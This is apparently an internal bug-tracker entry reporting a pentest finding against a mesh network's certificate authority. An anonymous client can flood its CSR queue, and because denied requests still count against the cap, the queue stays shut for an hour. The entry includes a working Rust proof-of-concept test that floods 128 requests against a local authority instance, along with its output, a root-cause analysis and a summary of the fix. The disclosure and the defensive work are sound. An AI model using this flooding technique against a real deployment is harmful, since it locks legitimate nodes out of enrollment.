---
# wf-rz93
title: 'fix(auth): an anonymous caller fills the csr queue, and denying the flood keeps it shut for an hour'
status: completed
type: bug
priority: critical
tags:
    - type::security
    - found-by::pentest
    - area::auth
created_at: 2026-12-31T06:49:00Z
updated_at: 2026-12-31T13:23:20Z
---

**Attacker:** a management client at the enrollment tier: no certificate, no account, one source IP. They need to reach the provider's management port and complete the raw-public-key TLS handshake with any key they generate. On a provider with `enrollment_token` set they also need the token. The deployed CA sets none (`nix/machines/wayfinder-ca/common.nix:291` sets `auto_approve = false` and nothing sets `enrollment_token`), so its internet-facing `SubmitCsr` is open to this. That is why this bean is `critical`, under the penetration-tester's rule that a finding is critical when its PoC works against a surface the deployed CA exposes. On its own merits it is a bounded denial of service (`normal`).

**Impact:** nobody new can join the mesh, and the operator's tools hide why.

1. The attacker sends 128 `SubmitCsr`s, each under a freshly generated key whose MAC derives correctly, so each one is parked as pending. The per-source limiter (5-token burst, then one token every 5 s, `transport.rs:183,190`) allows this from one IP in about 620 s. That fills `MAX_HELD_CSRS` (`authority.rs:164`), and every new node is then refused with *"the provider's certificate-signing queue is full; an operator must approve or deny the requests already held before new ones are accepted"* (`authority.rs:2446-2461`).
2. Design 05 §3.1 accepted a full queue because it "degrades to 'the queue is full, an operator must drain it', which is visible and recoverable". **Draining does not work.** `deny_csr` (`authority.rs:2564-2580`) does not remove the row. It sets it to `Denied` and resets `requested_at` to now, so the tombstone still counts against the cap for another full `pending_ttl_secs` (3600 s by default, and not settable at runtime). `approve_csr` does the same with an `Approved` row that the attacker never collects.
3. `list_pending` (`authority.rs:2478-2490`) shows only `Pending` rows. Once the operator has denied the flood, the dashboard and `wayfinderctl provider requests` show an **empty queue**, while every new CSR is still refused with a message telling the operator to drain it.
4. So the operator's natural response, denying the junk, turns a full queue into a guaranteed outage of one `pending_ttl_secs` (3600 s) from the moment of the denial. When the tombstones expire together, the attacker refills the queue in another ~620 s with the same budget, and a legitimate node has to win slots from the flood and then be found by the operator among ~128 junk rows.

Who is hurt: every node enrolling for the first time, and every member whose certificate has lapsed (the deployed TTL is one week, `common.nix:285`), since both go through the held queue. Live holders renewing are not affected; that path returns before the cap (`live_holder` at `authority.rs:2330`).

**Proof of concept:** run against `2257e3d` with a local `CertAuthority` only, built with the deployed CA's provider posture. The clock is stepped to model the per-source limiter's pacing from one IP. Save as `libs/wayfinder-server/tests/pentest_poc_scratch.rs`, then run `cargo nextest run -p wayfinder-server --test pentest_poc_scratch --no-capture`:

```rust
//! SCRATCH PoC — not committed.
use wayfinder::config::ProviderConfig;
use wayfinder_auth::Keypair;
use wayfinder_protos::service::CsrOutcome;
use wayfinder_server::{CertAuthority, MeshAuthority};

#[test]
fn poc_denied_flood_holds_the_csr_queue_shut() {
    // The deployed CA's posture: approval required, no enrollment token,
    // default pending TTL (3600 s).
    let cfg = ProviderConfig {
        root_seed_path: String::new(), mesh_id: 0xABCD, cert_ttl_secs: 7 * 24 * 3600,
        enrollment_token: None, auto_approve: false, allow_unbounded_cert_ttl: false,
        pending_ttl_secs: 3600, state_path: None, headscale: None,
    };
    let mut ca = CertAuthority::from_config(&[1; 32], &cfg).unwrap();
    let t0 = 1_800_000_000u64;
    // Attacker: fresh keys per CSR, paced to the per-source limiter
    // (5-token burst, then one token every 5 s): 128 rows by t0 + 620 s.
    let mut flood = Vec::new();
    for i in 0..128u32 {
        ca.set_now_unix(t0 + 5 * u64::from(i.saturating_sub(4)));
        let mut seed = [0u8; 32];
        seed[..4].copy_from_slice(&i.to_le_bytes());
        seed[31] = 0xAA;
        let k = Keypair::from_seed(&seed);
        let mac = k.derived_mac().0;
        assert!(matches!(ca.submit_csr(&mac, &k.ed_pubkey(), &k.x_pubkey(), "").unwrap(), CsrOutcome::Pending));
        flood.push(mac);
    }
    println!("t+620: pending rows the operator sees: {}", ca.list_pending().len());

    // Operator does what the refusal tells them: deny the junk.
    ca.set_now_unix(t0 + 700);
    for mac in &flood { ca.deny_csr(mac).unwrap(); }
    println!("t+700: operator denied all 128; pending rows the operator now sees: {}", ca.list_pending().len());

    // A real new node tries to enroll, every 5 s, for the next hour.
    let victim = Keypair::from_seed(&[7; 32]);
    let vmac = victim.derived_mac().0;
    let (mut refused, mut first_ok) = (0, None);
    let mut msg = String::new();
    let mut t = t0 + 705;
    while t <= t0 + 700 + 3700 {
        ca.set_now_unix(t);
        match ca.submit_csr(&vmac, &victim.ed_pubkey(), &victim.x_pubkey(), "").unwrap() {
            CsrOutcome::Rejected(r) => { refused += 1; msg = r; }
            _ => { first_ok = Some(t - t0); break; }
        }
        t += 5;
    }
    println!("victim refused {refused} times, last reason: {msg:?}");
    println!("victim first queued at t+{first_ok:?} s");
    assert!(refused >= 700);
}
```

Output:

```
t+620: pending rows the operator sees: 128
t+700: operator denied all 128; pending rows the operator now sees: 0
victim refused 720 times, last reason: "the provider's certificate-signing queue is full; an operator must approve or deny the requests already held before new ones are accepted"
victim first queued at t+Some(4305) s
test poc_denied_flood_holds_the_csr_queue_shut ... ok
```

**Why it works:**
- `authority.rs:2446`: the cap counts every held row, whatever its status.
- `authority.rs:2574-2577`: denying keeps the row and restarts its TTL (`approve_csr` at `authority.rs:2552-2558` does the same).
- `authority.rs:1910-1928`: the only thing that removes a row is TTL expiry.
- `authority.rs:2482`: the operator's view filters out the rows that are still blocking the queue.

**Limits:**
- Run against the authority directly. The limiter's pacing is modelled by stepping the clock to the constants in `transport.rs:183,190`, not driven over a real TLS connection. Over the wire the request would also pass the connection limiter (`CONNECT_BURST`/`CONNECT_REFILL_PER_SEC`) and the per-source share of `PreAuthSlots`, which allow far more than one `SubmitCsr` per 5 s needs.
- Not run against the deployed CA, by the rules of engagement. The claim that it applies there rests on its config (no `enrollment_token`, default `pending_ttl_secs`), and an operator could have set a token at runtime since.
- More source IPs (an IPv6 prefix: the limiter keys on the full `IpAddr`) refill faster, and shrink the window a legitimate node has to win a slot once the tombstones expire.
- Made harmless by an `enrollment_token` (the attacker then needs it), which is also the only runtime mitigation an operator has today. Setting one does not free the rows already held.

**Fix direction (for the owner):** a decided row should not hold a slot that only a pending row should need. For example, a `Denied` tombstone could be dropped from the cap's count (or kept under a separate, smaller bound). Also, the "queue is full" path should report how many rows are decided rather than pending, so the operator's view matches the refusal. Whether denial tombstones still need to outlive a denial at all (they stop the same key from re-submitting at once) is the owner's call.

**Suggested owner:** security-engineer (`libs/wayfinder-server/src/authority.rs`, design 05).

## Summary of Changes

`submit_csr`'s cap (`libs/wayfinder-server/src/authority.rs`, the `pending >= MAX_HELD_CSRS` check) now counts only `Pending` rows, so denying or approving a flood frees its slots at once instead of after `pending_ttl_secs`. The refusal now names the same rows `list_pending` shows. Decided rows stay held, so a denied key still reads its rejection and cannot re-open its MAC. The deployed CA reaches this through `SubmitCsr` → `authority_task` → `CertAuthority::submit_csr`. Test: `authority::tests::deciding_every_held_csr_reopens_a_full_queue`; the bean's PoC now queues the victim at t+705 s rather than t+4305 s.

Not changed: an anonymous source can still refill 128 pending rows in about 620 s once the operator drains them. The only mitigation for that is an `enrollment_token`, which the deployed CA does not set.
